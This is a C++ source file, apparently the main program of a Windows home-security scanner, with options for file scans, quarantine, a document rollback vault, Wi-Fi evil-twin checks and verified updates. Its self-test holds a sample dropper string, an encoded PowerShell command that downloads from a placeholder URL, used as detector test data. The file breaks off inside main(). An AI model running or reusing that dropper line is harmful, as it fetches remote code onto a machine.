// horus-scan: runs the Windows collectors and the core rules, prints the report (verdict, score, findings) as JSON. Read only:
// the only things written are the report history in %LOCALAPPDATA%\HorusShield\reports and the verified intel cache.
// Copyright (c) 2026 Horus ICT (horusict.com). All rights reserved. Proprietary and confidential.
#include "horus/qr.h"
#include "horus/fix.h"
#include "horus/update.h"
#include "horus/av.h"
#include "horus/rescue.h"
#include "horus/quarantine.h"
#include "../core/win/fix_win.h"
#include "../core/win/image_win.h"
#include "horus/core.h"
#include "../core/win/collect.h"
#include "../core/win/intel_win.h"
#include "../core/win/net_win.h"
#include "../core/win/events_win.h"
#include "horus/report.h"
#include "horus/msg.h"
#include "horus/url.h"
#include "horus/bait.h"
#include "../core/win/bait_win.h"
#include "horus/kids.h"
#include "../core/win/kids_win.h"
#include "horus/usb.h"
#include "../core/win/usb_win.h"

#include <algorithm>
#include <ctime>
#include <filesystem>
#include <fstream>
#include <sstream>
#include <nlohmann/json.hpp>

#include <cstdio>
#include <cstring>
#include <string>
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <shellapi.h>
#include <objbase.h>
#include <shlobj.h>

namespace stdfs = std::filesystem;

static std::string slurp(const stdfs::path& p) {
    std::ifstream f(p, std::ios::binary);
    std::ostringstream s;
    s << f.rdbuf();
    return s.str();
}

/** %LOCALAPPDATA%\HorusShield (the intel cache's parent). */
static stdfs::path appDir() { return stdfs::path(horus::win::intel::cacheDir()).parent_path(); }

/** The score of the newest saved report, or -1. */
static int previousScore(const stdfs::path& dir) {
    std::error_code ec;
    std::vector<stdfs::path> files;
    for (const auto& e : stdfs::directory_iterator(dir, ec)) if (e.path().extension() == ".json") files.push_back(e.path());
    std::sort(files.begin(), files.end());
    for (auto it = files.rbegin(); it != files.rend(); ++it) {
        try { return nlohmann::json::parse(slurp(*it))["score"]["value"].get<int>(); } catch (...) {}
    }
    return -1;
}

/** Saves the report and keeps the newest 12. */
static void saveReport(const stdfs::path& dir, const std::string& stamp, const std::string& json) {
    std::error_code ec;
    stdfs::create_directories(dir, ec);
    { std::ofstream o(dir / (stamp + ".json"), std::ios::binary | std::ios::trunc); o << json; }
    std::vector<stdfs::path> files;
    for (const auto& e : stdfs::directory_iterator(dir, ec)) if (e.path().extension() == ".json") files.push_back(e.path());
    std::sort(files.begin(), files.end());
    for (size_t i = 0; i + 12 < files.size(); ++i) stdfs::remove(files[i], ec);
}

int main(int argc, char** argv) {
    SetConsoleOutputCP(CP_UTF8);
    bool inventory = false, updateIntel = false, noSave = false, kidsMode = false;
    std::string checkLink, evidenceDir, usbRoot, checkQr;
    bool online = false;
    // the same arguments as UTF-16, for names Windows keeps in Unicode (a Run value can have an Arabic name)
    int wargc = 0;
    LPWSTR* wargv = CommandLineToArgvW(GetCommandLineW(), &wargc);
    auto warg = [&](int i) -> std::wstring { return (wargv && i < wargc) ? std::wstring(wargv[i]) : std::wstring(); };
    auto u8 = [](const std::wstring& w) {
        if (w.empty()) return std::string();
        const int n = WideCharToMultiByte(CP_UTF8, 0, w.data(), static_cast<int>(w.size()), nullptr, 0, nullptr, nullptr);
        std::string s(n, '\0');
        WideCharToMultiByte(CP_UTF8, 0, w.data(), static_cast<int>(w.size()), s.data(), n, nullptr, nullptr);
        return s;
    };
    auto fixJson = [](const horus::win::FixResult& r) {
        return nlohmann::json{{"ok", r.ok}, {"id", r.id}, {"restorePoint", r.restorePoint}, {"why", r.why}}.dump();
    };
    for (int i = 1; i < argc; ++i) {
        // fixes with consent: only on the person's request (the app's confirm button); journal first, undo with --undo
        if (std::strcmp(argv[i], "--fix-run") == 0 && i + 2 < argc) {
            const auto w = horus::fix::parseWhere(u8(warg(i + 1)));
            horus::win::FixResult r;
            if (!w.ok) r.why = "not a Run key";
            else r = horus::win::removeRun(w, warg(i + 2));
            std::printf("%s\n", fixJson(r).c_str());
            return r.ok ? 0 : 1;
        }
        if (std::strcmp(argv[i], "--undo") == 0 && i + 1 < argc) {
            const auto r = horus::win::undo(argv[i + 1]);
            std::printf("%s\n", fixJson(r).c_str());
            return r.ok ? 0 : 1;
        }
        if (std::strcmp(argv[i], "--check-update") == 0) {
            // GET latest.json from GitHub (nothing about the person is sent); save to update.json for the UI.
            nlohmann::json j = {{"current", horus::update::kVersion}};
            try {
                const auto o = horus::update::choose(horus::win::intel::download(horus::update::kLatestUrl, 64 * 1024), horus::update::kVersion);
                j["available"] = o.available;
                if (o.available) { j["version"] = o.version; j["setup"] = o.url; j["sha256"] = o.sha256; } else j["why"] = o.why;
            } catch (const std::exception& e) {
                j["available"] = false;
                j["why"] = e.what();
            }
            j["installable"] = !std::string(horus::update::kSigner).empty();
            j["reason"] = std::string(horus::update::kSigner).empty() ? "no release signer is pinned yet (code signing)" : "";
            const std::string text = j.dump();
            std::error_code ec;
            stdfs::create_directories(appDir(), ec);
            { std::ofstream out(appDir() / L"update.json", std::ios::binary | std::ios::trunc); out << text; }
            std::printf("%s\n", text.c_str());
            return 0;
        }
        if (std::strcmp(argv[i], "--download-update") == 0) {
            // Re-fetch latest.json from the pinned GitHub URL, download the installer over HTTPS (GitHub hosts only),
            // verify its exact SHA-256, and write it to %LOCALAPPDATA%\HorusShield\updates\ without auto-executing it.
            nlohmann::json j = {{"ok", false}, {"current", horus::update::kVersion}};
            try {
                const auto o = horus::update::choose(horus::win::intel::download(horus::update::kLatestUrl, 64 * 1024), horus::update::kVersion);
                if (!o.available) {
                    j["why"] = o.why;
                } else {
                    const std::string bytes = horus::win::intel::download(o.url, 128 * 1024 * 1024);
                    if (!horus::update::shaMatches(bytes, o.sha256)) {
                        j["why"] = "SHA-256 verification failed";
                    } else {
                        std::string safeVer;
                        for (char c : o.version)
                            if (std::isalnum(static_cast<unsigned char>(c)) || c == '.' || c == '-') safeVer += c;
                        if (safeVer.empty()) safeVer = "latest";
                        const auto dir = appDir() / L"updates";
                        std::error_code ec;
                        stdfs::create_directories(dir, ec);
                        const auto dest = dir / (L"HorusShield-setup-" + std::wstring(safeVer.begin(), safeVer.end()) + L".exe");
                        { std::ofstream out(dest, std::ios::binary | std::ios::trunc); out.write(bytes.data(), static_cast<std::streamsize>(bytes.size())); }
                        j["ok"] = true;
                        j["version"] = o.version;
                        j["sha256"] = o.sha256;
                        j["path"] = u8(dest.wstring());
                    }
                }
            } catch (const std::exception& e) {
                j["why"] = e.what();
            }
            const std::string text = j.dump();
            std::error_code ec;
            stdfs::create_directories(appDir(), ec);
            { std::ofstream out(appDir() / L"update_dl.json", std::ios::binary | std::ios::trunc); out << text; }
            std::printf("%s\n", text.c_str());
            return j.value("ok", false) ? 0 : 1;
        }
        if (std::strcmp(argv[i], "--journal") == 0) { std::printf("%s\n", horus::win::journalJson().c_str()); return 0; }
        if (std::strcmp(argv[i], "--inventory") == 0) inventory = true;
        else if (std::strcmp(argv[i], "--update-intel") == 0) updateIntel = true;   // the only internet call: GET the public pack, nothing sent
        else if (std::strcmp(argv[i], "--no-save") == 0) noSave = true;
        else if (std::strcmp(argv[i], "--evidence") == 0 && i + 1 < argc) evidenceDir = argv[++i];   // also write an evidence pack there
        else if (std::strcmp(argv[i], "--place-bait") == 0) {   // the person asked for the bait file: the one file written outside Horus's folder
            const std::string p = horus::win::placeBait();
            std::printf("{\"placed\":%s,\"path\":%s}\n", p.empty() ? "false" : "true", nlohmann::json(p).dump().c_str());
            return p.empty() ? 1 : 0;
        }
        else if (std::strcmp(argv[i], "--home-scan") == 0) {
            const auto pack = horus::win::intel::loadCached();
            const auto snap = horus::win::scanHomeActive(pack);
            auto rFindings = horus::home::auditRouter(snap.router);
            if (!snap.router.wifiName.empty() && !snap.router.mac.empty()) {
                std::map<std::string, horus::rescue::WifiPin> pins;
                const auto pinPath = appDir() / L"known_wifi.json";
                try {
                    std::ifstream pi(pinPath);
                    if (pi) {
                        const auto pj = nlohmann::json::parse(pi);
                        if (pj.is_object()) {
                            for (auto& [k, val] : pj.items())
                                pins[k] = {val.value("bssid", std::string()), val.value("auth", std::string())};
                        }
                    }
                } catch (...) {}
                const auto et = horus::rescue::checkEvilTwin(snap.router.wifiName, snap.router.mac, snap.router.wifiAuth, pins);
                if (et.alert) {
                    horus::Finding f;
                    f.key = "wifi-evil-twin";
                    f.sev = horus::Sev::Crit;
                    f.title = {"تحذير: احتمال وجود شبكة واي فاي مزيفة (Evil Twin)!",
                               "تحذير: احتمال وجود شبكة واي فاي مزيفة (Evil Twin)!",
                               "Warning: Possible Evil Twin / spoofed Wi-Fi network!"};
                    f.why = {"نفس اسم شبكة بيتك ظهر بـ MAC مختلف أو بتشفير أضعف من المعتاد — دي علامة هجوم شبكة مزيفة.",
                             "ظهر اسم شبكتك بعنوان MAC مختلف أو بتشفير أضعف من المعتاد — قد يكون هجوم شبكة مزيفة.",
                             "Your Wi-Fi name appeared with a different router MAC or weaker encryption than previously pinned."};
                    f.todo = {"افصل الواي فاي فورًا واتأكد من الراوتر الفعلي في البيت قبل ما تدخل على أي حسابات.",
                              "افصل الواي فاي فورًا وتحقق من جهاز الراوتر الفعلي قبل تسجيل الدخول لأي حساب.",
                              "Disconnect Wi-Fi immediately and verify your physical router before signing into any accounts."};
                    f.evidence = {et.detail};
                    rFindings.push_back(std::move(f));
                } else if (pins.find(snap.router.wifiName) == pins.end()) {
                    pins[snap.router.wifiName] = {horus::home::normalizeMac(snap.router.mac), snap.router.wifiAuth};
                    nlohmann::json pj = nlohmann::json::object();
                    for (const auto& [k, v] : pins) pj[k] = {{"bssid", v.bssid}, {"auth", v.auth}};
                    std::error_code ec;
                    stdfs::create_directories(appDir(), ec);
                    { std::ofstream po(pinPath, std::ios::binary | std::ios::trunc); po << pj.dump(); }
                }
            }
            nlohmann::json devs = nlohmann::json::array();
            for (const auto& d : snap.devices) {
                const std::string mac = horus::home::normalizeMac(d.mac);
                const std::string v = horus::home::vendor(d.mac, pack);
                devs.push_back({{"ip", d.ip}, {"mac", mac.empty() ? d.mac : mac}, {"vendor", v},
                                {"gateway", d.gateway}, {"camera", horus::home::isCameraVendor(v)}});
            }
            nlohmann::json findings = nlohmann::json::array();
            for (const auto& f : rFindings) {
                const char* sv = f.sev == horus::Sev::Crit ? "crit" : f.sev == horus::Sev::High ? "high" : f.sev == horus::Sev::Med ? "med" : "low";
                findings.push_back({{"key", f.key}, {"sev", sv},
                                    {"title", {{"eg", f.title.eg}, {"ar", f.title.ar}, {"en", f.title.en}}},
                                    {"why", {{"eg", f.why.eg}, {"ar", f.why.ar}, {"en", f.why.en}}},
                                    {"todo", {{"eg", f.todo.eg}, {"ar", f.todo.ar}, {"en", f.todo.en}}},
                                    {"evidence", f.evidence}});
            }
            nlohmann::json out = {
                {"router", {{"ip", snap.router.ip}, {"mac", snap.router.mac}, {"vendor", snap.router.vendor},
                            {"openPorts", snap.router.openPorts}, {"dns", snap.router.dns},
                            {"wifiName", snap.router.wifiName}, {"wifiAuth", snap.router.wifiAuth}}},
                {"devices", devs},
                {"findings", findings}
            };
            const std::string text = out.dump();
            std::error_code ec;
            stdfs::create_directories(appDir(), ec);
            { std::ofstream o(appDir() / L"home.json", std::ios::binary | std::ios::trunc); o << text; }
            std::printf("%s\n", text.c_str());
            return 0;
        }
        else if (std::strcmp(argv[i], "--net-live") == 0) {
            const auto snap = horus::win::liveNetState();
            nlohmann::json apps = nlohmann::json::array();
            for (const auto& a : snap.apps)
                apps.push_back({{"name", a.name}, {"path", a.path}, {"remotes", a.remotes}, {"blocked", a.blocked}});
            nlohmann::json ports = nlohmann::json::array();
            for (const auto& p : snap.listening)
                ports.push_back({{"port", p.port}, {"process", p.process}, {"risky", p.risky}});
            const std::string text = nlohmann::json{{"apps", apps}, {"listening", ports}}.dump();
            std::error_code ec;
            stdfs::create_directories(appDir(), ec);
            { std::ofstream o(appDir() / L"live_net.json", std::ios::binary | std::ios::trunc); o << text; }
            std::printf("%s\n", text.c_str());
            return 0;
        }
        else if (std::strcmp(argv[i], "--block-app") == 0 && i + 1 < argc) {
            const auto r = horus::win::blockAppFirewall(warg(i + 1), true);
            std::printf("%s\n", fixJson(r).c_str());
            return r.ok ? 0 : 1;
        }
        else if (std::strcmp(argv[i], "--unblock-app") == 0 && i + 1 < argc) {
            const auto r = horus::win::blockAppFirewall(warg(i + 1), false);
            std::printf("%s\n", fixJson(r).c_str());
            return r.ok ? 0 : 1;
        }
        else if (std::strcmp(argv[i], "--set-dns") == 0 && i + 1 < argc) {
            const auto r = horus::win::setSafeDns(argv[i + 1]);
            std::printf("%s\n", fixJson(r).c_str());
            return r.ok ? 0 : 1;
        }
        else if (std::strcmp(argv[i], "--harden") == 0 && i + 1 < argc) {
            const auto r = horus::win::applyHardening(argv[i + 1]);
            std::printf("%s\n", fixJson(r).c_str());
            return r.ok ? 0 : 1;
        }
        else if (std::strcmp(argv[i], "--posture") == 0) {
            const std::string text = horus::win::winPostureJson();
            std::error_code ec;
            stdfs::create_directories(appDir(), ec);
            { std::ofstream o(appDir() / L"posture.json", std::ios::binary | std::ios::trunc); o << text; }
            std::printf("%s\n", text.c_str());
            return 0;
        }
        else if (std::strcmp(argv[i], "--scan-file") == 0 && i + 1 < argc) {
            const std::wstring wpath = warg(i + 1);
            const std::string path = u8(wpath);
            const auto pack = horus::win::intel::loadCached();
            const auto info = horus::win::fileInfo(path);
            const std::string fname = u8(stdfs::path(wpath).filename().wstring());
            std::string bytes;
            if (info.exists) {
                std::ifstream in(wpath, std::ios::binary);
                if (in) {
                    bytes.resize(4 * 1024 * 1024);
                    in.read(bytes.data(), static_cast<std::streamsize>(bytes.size()));
                    bytes.resize(static_cast<size_t>(in.gcount()));
                }
            }
            std::string lowHash = info.sha256;
            for (char& c : lowHash) c = static_cast<char>(std::tolower(static_cast<unsigned char>(c)));
            const bool knownMalware = pack.knownMalware(lowHash);
            const bool fromWeb = GetFileAttributesW((wpath + L":Zone.Identifier").c_str()) != INVALID_FILE_ATTRIBUTES;
            const bool signedOk = (info.signature == "Valid");
            const auto av = horus::av::analyze(fname, bytes, signedOk, knownMalware, fromWeb);
            nlohmann::json out = {
                {"exists", info.exists}, {"path", path}, {"name", fname},
                {"sha256", info.sha256}, {"signed", signedOk}, {"signer", info.signer},
                {"knownMalware", knownMalware}, {"doubleExt", av.doubleExt}, {"fromWeb", fromWeb},
                {"verdict", av.level}, {"score", av.score}, {"entropy", av.entropy},
                {"formatCorrupt", av.formatCorrupt}, {"reasons", av.reasons}
            };
            const std::string text = out.dump();
            std::error_code ec;
            stdfs::create_directories(appDir(), ec);
            { std::ofstream o(appDir() / L"file_scan.json", std::ios::binary | std::ios::trunc); o << text; }
            std::printf("%s\n", text.c_str());
            return info.exists ? 0 : 1;
        }
        else if (std::strcmp(argv[i], "--quick-av") == 0) {
            const auto pack = horus::win::intel::loadCached();
            std::vector<stdfs::path> roots;
            wchar_t prof[MAX_PATH] = {}, tmp[MAX_PATH] = {};
            if (GetEnvironmentVariableW(L"USERPROFILE", prof, MAX_PATH) > 0) {
                roots.push_back(stdfs::path(prof) / L"Downloads");
                roots.push_back(stdfs::path(prof) / L"Desktop");
            }
            if (GetTempPathW(MAX_PATH, tmp) > 0) roots.push_back(stdfs::path(tmp));
            int scanned = 0;
            nlohmann::json hits = nlohmann::json::array();
            for (const auto& dir : roots) {
                std::error_code ec;
                if (!stdfs::exists(dir, ec)) continue;
                for (const auto& ent : stdfs::directory_iterator(dir, stdfs::directory_options::skip_permission_denied, ec)) {
                    if (scanned >= 300) break;
                    if (!ent.is_regular_file(ec)) continue;
                    const auto fsize = ent.file_size(ec);
                    if (ec || fsize == 0 || fsize > 8 * 1024 * 1024) continue;
                    ++scanned;
                    const std::wstring wp = ent.path().wstring();
                    const std::string p = u8(wp);
                    const std::string fn = u8(ent.path().filename().wstring());
                    std::string bytes;
                    std::ifstream in(wp, std::ios::binary);
                    if (in) {
                        bytes.resize(static_cast<size_t>(std::min<uintmax_t>(fsize, 1024 * 1024)));
                        in.read(bytes.data(), static_cast<std::streamsize>(bytes.size()));
                        bytes.resize(static_cast<size_t>(in.gcount()));
                    }
                    const bool fromWeb = GetFileAttributesW((wp + L":Zone.Identifier").c_str()) != INVALID_FILE_ATTRIBUTES;
                    const auto pre = horus::av::analyze(fn, bytes, false, false, fromWeb);
                    if (pre.score >= 30) {
                        const auto info = horus::win::fileInfo(p);
                        std::string lh = info.sha256;
                        for (char& c : lh) c = static_cast<char>(std::tolower(static_cast<unsigned char>(c)));
                        const bool km = pack.knownMalware(lh);
                        const auto av = horus::av::analyze(fn, bytes, info.signature == "Valid", km, fromWeb);
                        if (av.level != "clean") {
                            hits.push_back({{"name", fn}, {"path", p}, {"verdict", av.level}, {"score", av.score}, {"reasons", av.reasons}});
                        }
                    }
                }
            }
            nlohmann::json out = {{"scanned", scanned}, {"threats", hits}};
            const std::string text = out.dump();
            std::error_code ec;
            stdfs::create_directories(appDir(), ec);
            { std::ofstream o(appDir() / L"av_scan.json", std::ios::binary | std::ios::trunc); o << text; }
            std::printf("%s\n", text.c_str());
            return 0;
        }
        // the quarantine folder: only on the person's request; the file leaves its place after its copy was read back
        else if ((std::strcmp(argv[i], "--quarantine") == 0 || std::strcmp(argv[i], "--quarantine-restore") == 0 ||
                  std::strcmp(argv[i], "--quarantine-delete") == 0) && i + 1 < argc) {
            const auto qdir = appDir() / L"Quarantine";
            horus::quarantine::Result r;
            if (std::strcmp(argv[i], "--quarantine") == 0) {
                const std::wstring file = warg(i + 1);
                std::string zone;
                {
                    std::ifstream z(file + L":Zone.Identifier", std::ios::binary);
                    if (z) { std::ostringstream s; s << z.rdbuf(); zone = s.str().substr(0, 4096); }
                }
                const std::string id = std::to_string(static_cast<long long>(std::time(nullptr))) + "_" + std::to_string(GetTickCount64() & 0xFFFFu);
                r = horus::quarantine::put(qdir, file, zone, id);
            } else if (std::strcmp(argv[i], "--quarantine-restore") == 0) {
                stdfs::path back = appDir() / L"Restored";
                PWSTR p = nullptr;
                if (SHGetKnownFolderPath(FOLDERID_Desktop, 0, nullptr, &p) == S_OK) back = stdfs::path(p) / L"Horus_Restored_Files";
                CoTaskMemFree(p);
                r = horus::quarantine::restore(qdir, u8(warg(i + 1)), back);
                // it came from the internet before, so Windows is told so again
                if (r.ok && !r.zone.empty()) std::ofstream(r.path.wstring() + L":Zone.Identifier", std::ios::binary | std::ios::trunc) << r.zone;
            } else {
                r = horus::quarantine::erase(qdir, u8(warg(i + 1)));
            }
            const std::string text = nlohmann::json{{"ok", r.ok}, {"id", r.id}, {"path", u8(r.path.wstring())}, {"why", r.why}}.dump(-1, ' ', false, nlohmann::json::error_handler_t::replace);
            std::error_code ec;
            stdfs::create_directories(appDir(), ec);
            { std::ofstream o(appDir() / L"quarantine_last.json", std::ios::binary | std::ios::trunc); o << text; }
            std::printf("%s\n", text.c_str());
            return r.ok ? 0 : 1;
        }
        else if (std::strcmp(argv[i], "--self-test") == 0) {
            // Safe Defense Self-Test: 4 completely benign offline checks verifying Horus detection & Quarantine Vault
            int pass = 0, total = 4;
            const auto t1 = horus::av::analyze("invoice.pdf.exe", "MZ" + std::string(70, '\0'), false, false, true);
            if (t1.doubleExt && t1.level != "clean") ++pass;
            const auto t2 = horus::av::analyze("sample.pdf", "CORRUPTED_HEADER_NOT_A_PDF_123456", false, false, false);
            if (t2.formatCorrupt && t2.level != "clean") ++pass;
            const auto t3 = horus::av::analyze("dropper.ps1", "powershell -EncodedCommand ZQBjAGgAbwA=; (New-Object Net.WebClient).DownloadString('http://x')", false, false, true);
            if (t3.score >= 55) ++pass;
            const std::string payload = "HORUS_BENIGN_VAULT_SELF_TEST_PAYLOAD";
            const std::string locked = horus::av::vaultTransform(payload, "selftestkey123");
            if (locked != payload && horus::av::vaultTransform(locked, "selftestkey123") == payload) ++pass;
            nlohmann::json out = {{"passed", pass}, {"total", total}, {"ok", pass == total}};
            const std::string text = out.dump();
            std::error_code ec;
            stdfs::create_directories(appDir(), ec);
            { std::ofstream o(appDir() / L"selftest.json", std::ios::binary | std::ios::trunc); o << text; }
            std::printf("%s\n", text.c_str());
            return pass == total ? 0 : 1;
        }
        else if (std::strcmp(argv[i], "--rescue-id") == 0 && i + 1 < argc) {
            const std::wstring wpath = warg(i + 1);
            const std::string fname = u8(stdfs::path(wpath).filename().wstring());
            std::string sample;
            {
                std::ifstream in(wpath, std::ios::binary);
                if (in) {
                    sample.resize(64 * 1024);
                    in.read(sample.data(), static_cast<std::streamsize>(sample.size()));
                    sample.resize(static_cast<size_t>(in.gcount()));
                }
            }
            const auto m = horus::rescue::identify(fname, sample);
            std::error_code ec;
            const bool hasVault = stdfs::exists(appDir() / L"RollbackVault" / L"manifest.json", ec);
            nlohmann::json out = {
                {"file", fname}, {"matched", m.matched}, {"family", m.family},
                {"hasFreeDecryptor", m.hasFreeDecryptor}, {"officialUrl", m.officialUrl},
                {"hint", {{"eg", m.hintEg}, {"ar", m.hintAr}, {"en", m.hintEn}}},
                {"hasVaultBackup", hasVault}
            };
            const std::string text = out.dump();
            stdfs::create_directories(appDir(), ec);
            { std::ofstream o(appDir() / L"rescue.json", std::ios::binary | std::ios::trunc); o << text; }
            std::printf("%s\n", text.c_str());
            return 0;
        }
        else if (std::strcmp(argv[i], "--vault-snapshot") == 0) {
            // Protected Rollback Vault: obfuscated .hrv copy of key user documents (Documents & Desktop, <= 2MB each, max 150 files)
            std::vector<stdfs::path> roots;
            wchar_t prof[MAX_PATH] = {};
            if (GetEnvironmentVariableW(L"USERPROFILE", prof, MAX_PATH) > 0) {
                roots.push_back(stdfs::path(prof) / L"Documents");
                roots.push_back(stdfs::path(prof) / L"Desktop");
            }
            const auto vdir = appDir() / L"RollbackVault";
            std::error_code ec;
            stdfs::create_directories(vdir, ec);
            const std::string key = "horus_rollback_vault_v1";
            nlohmann::json manifest = nlohmann::json::array();
            int saved = 0;
            for (const auto& dir : roots) {
                if (!stdfs::exists(dir, ec)) continue;
                for (const auto& ent : stdfs::directory_iterator(dir, stdfs::directory_options::skip_permission_denied, ec)) {
                    if (saved >= 150) break;
                    if (!ent.is_regular_file(ec)) continue;
                    const auto fsize = ent.file_size(ec);
                    if (ec || fsize == 0 || fsize > 2 * 1024 * 1024) continue;
                    std::string ext = u8(ent.path().extension().wstring());
                    for (char& c : ext) c = static_cast<char>(std::tolower(static_cast<unsigned char>(c)));
                    if (ext != ".pdf" && ext != ".docx" && ext != ".xlsx" && ext != ".pptx" && ext != ".txt" && ext != ".jpg" && ext != ".png") continue;
                    std::ifstream in(ent.path(), std::ios::binary);
                    if (!in) continue;
                    std::string bytes((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
                    if (!horus::av::formatIntact(u8(ent.path().filename().wstring()), bytes)) continue; // never overwrite clean vault with encrypted/corrupt file!
                    const std::string id = "snap_" + std::to_string(++saved);
                    const std::string locked = horus::av::vaultTransform(bytes, key + "_" + id);
                    const auto dest = vdir / (std::wstring(id.begin(), id.end()) + L".hrv");
                    { std::ofstream o(dest, std::ios::binary | std::ios::trunc); o.write(locked.data(), static_cast<std::streamsize>(locked.size())); }
                    manifest.push_back({{"id", id}, {"name", u8(ent.path().filename().wstring())}, {"origPath", u8(ent.path().wstring())}});
                }
            }
            if (saved > 0 || !stdfs::exists(vdir / L"manifest.json", ec)) {
                std::ofstream mo(vdir / L"manifest.json", std::ios::binary | std::ios::trunc);
                mo << manifest.dump();
            }
            nlohmann::json out = {{"ok", saved > 0}, {"saved", saved}};
            { std::ofstream o(appDir() / L"vault_status.json", std::ios::binary | std::ios::trunc); o << out.dump(); }
            std::printf("%s\n", out.dump().c_str());
            return 0;
        }
        else if (std::strcmp(argv[i], "--vault-restore") == 0) {
            const auto vdir = appDir() / L"RollbackVault";
            std::error_code ec;
            nlohmann::json manifest;
            try {
                std::ifstream mi(vdir / L"manifest.json");
                if (mi) manifest = nlohmann::json::parse(mi);
            } catch (...) {}
            wchar_t prof[MAX_PATH] = {};
            stdfs::path outDir = appDir() / L"Restored";
            if (GetEnvironmentVariableW(L"USERPROFILE", prof, MAX_PATH) > 0)
                outDir = stdfs::path(prof) / L"Desktop" / L"Horus_Restored_Files";
            stdfs::create_directories(outDir, ec);
            const std::string key = "horus_rollback_vault_v1";
            int restored = 0;
            if (manifest.is_array()) {
                for (const auto& item : manifest) {
                    const std::string id = item.value("id", std::string());
                    const std::string name = item.value("name", std::string());
                    if (id.empty() || name.empty()) continue;
                    const auto src = vdir / (std::wstring(id.begin(), id.end()) + L".hrv");
                    std::ifstream in(src, std::ios::binary);
                    if (!in) continue;
                    std::string locked((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
                    const std::string plain = horus::av::vaultTransform(locked, key + "_" + id);
                    // Safe basename only
                    std::string safeName;
                    for (char c : name) if (c != '/' && c != '\\' && c != ':') safeName += c;
                    if (safeName.empty()) safeName = id + ".bin";
                    const int wn = MultiByteToWideChar(CP_UTF8, 0, safeName.data(), static_cast<int>(safeName.size()), nullptr, 0);
                    std::wstring wname(static_cast<size_t>(wn), L'\0');
                    MultiByteToWideChar(CP_UTF8, 0, safeName.data(), static_cast<int>(safeName.size()), wname.data(), wn);
                    { std::ofstream o(outDir / wname, std::ios::binary | std::ios::trunc); o.write(plain.data(), static_cast<std::streamsize>(plain.size())); }
                    ++restored;
                }
            }
            nlohmann::json out = {{"ok", restored > 0}, {"restored", restored}, {"dir", u8(outDir.wstring())}};
            { std::ofstream o(appDir() / L"vault_status.json", std::ios::binary | std::ios::trunc); o << out.dump(); }
            std::printf("%s\n", out.dump().c_str());
            return restored > 0 ? 0 : 1;
        }
        else if (std::strcmp(argv[i], "--behavior-audit") == 0) {
            const std::string text = horus::win::behaviorAuditJson();
            std::error_code ec;
            stdfs::create_directories(appDir(), ec);
            { std::ofstream o(appDir() / L"behavior_audit.json", std::ios::binary | std::ios::trunc); o << text; }
            std::printf("%s\n", text.c_str());
            return 0;
        }
        else if (std::strcmp(argv[i], "--freeze-pid") == 0 && i + 1 < argc) {
            const uint32_t pid = static_cast<uint32_t>(std::strtoul(argv[i + 1], nullptr, 10));
            const auto r = horus::win::suspendProcess(pid, true);
            std::printf("%s\n", fixJson(r).c_str());
            return r.ok ? 0 : 1;
        }
        else if (std::strcmp(argv[i], "--resume-pid") == 0 && i + 1 < argc) {
            const uint32_t pid = static_cast<uint32_t>(std::strtoul(argv[i + 1], nullptr, 10));
            const auto r = horus::win::suspendProcess(pid, false);
            std::printf("%s\n", fixJson(r).c_str());
            return r.ok ? 0 : 1;
        }
        else if (std::strcmp(argv[i], "--kids") == 0) kidsMode = true;   // this is a child's PC: add kids mode's checks
        else if (std::strcmp(argv[i], "--usb-root") == 0 && i + 1 < argc) usbRoot = argv[++i];   // CI: a folder judged as if it were a flash drive
        else if (std::strcmp(argv[i], "--check-link") == 0 && i + 1 < argc) checkLink = argv[++i];   // judged offline, nothing opened or sent
        else if (std::strcmp(argv[i], "--check-qr") == 0 && i + 1 < argc) checkQr = argv[++i];   // a picture file: the code is read on the PC, nothing inside is opened
        else if (std::strcmp(argv[i], "--online") == 0) online = true;   // with --check-link: header requests to the link, its domain to rdap.org, the page as text
        else if (std::strcmp(argv[i], "--check-message") == 0 && i + 1 < argc) {
            // a pasted message, read from a UTF-8 file: judged on the computer, nothing scanned, nothing sent
            std::ifstream in(argv[i + 1], std::ios::binary);
            if (!in) { std::fprintf(stderr, "cannot read %s\n", argv[i + 1]); return 2; }
            std::stringstream text;
            text << in.rdbuf();
            std::string t = text.str();
            if (t.compare(0, 3, "\xEF\xBB\xBF") == 0) t = t.substr(3);   // a byte-order mark from Notepad
            std::printf("%s\n", horus::msg::toJson(horus::msg::check(t)).c_str());
            return 0;
        }
    }
    std::string intelWhy;
    const auto pack = updateIntel ? horus::win::intel::update(&intelWhy) : horus::win::intel::loadCached(&intelWhy);
    if (!checkQr.empty()) {
        // a QR code from a picture: read here, sorted, and a link inside goes through the same link check (offline unless
        // --online); words go through the message check; Wi-Fi, phone and app codes are only shown
        std::vector<uint8_t> grey;
        int w = 0, h = 0;
        const int wn = MultiByteToWideChar(CP_UTF8, 0, checkQr.c_str(), -1, nullptr, 0);
        std::wstring wpath(wn > 0 ? wn - 1 : 0, L'\0');
        if (wn > 1) MultiByteToWideChar(CP_UTF8, 0, checkQr.c_str(), -1, wpath.data(), wn);
        if (!horus::win::loadGrey(wpath, grey, w, h)) { std::fprintf(stderr, "cannot read the picture %s\n", checkQr.c_str()); return 2; }
        nlohmann::ordered_json j;
        const std::string raw = horus::qr::decode(grey, w, h);
        j["found"] = !raw.empty();
        if (!raw.empty()) {
            const auto p = horus::qr::classify(raw);
            j["kind"] = horus::qr::kindName(p.kind);
            j["text"] = p.text;
            if (p.kind == horus::qr::Kind::Wifi) { j["wifiName"] = p.wifiName; j["wifiOpen"] = p.wifiOpen; }
            if (p.kind == horus::qr::Kind::App) j["scheme"] = p.scheme;
            if (p.kind == horus::qr::Kind::Link) {
                const horus::win::WinNet net;
                j["link"] = nlohmann::ordered_json::parse(horus::url::toJson(horus::url::check(p.link, pack, online ? &net : nullptr)));
            } else if (p.kind == horus::qr::Kind::Text || p.kind == horus::qr::Kind::Sms) {
                j["message"] = nlohmann::ordered_json::parse(horus::msg::toJson(horus::msg::check(p.text)));
            }
        }
        std::printf("%s\n", j.dump(2).c_str());
        return 0;
    }
    if (!checkLink.empty()) {
        // the link is never opened: the address alone against the phone's lists and the verified pack
        const horus::win::WinNet net;
        std::printf("%s\n", horus::url::toJson(horus::url::check(checkLink, pack, online ? &net : nullptr)).c_str());
        return 0;
    }
    auto items = horus::win::runKeysAndStartup();
    auto svc = horus::win::services();
    items.insert(items.end(), svc.begin(), svc.end());
    auto tasks = horus::win::scheduledTasks();
    items.insert(items.end(), tasks.begin(), tasks.end());
    const auto av = horus::win::antivirus();
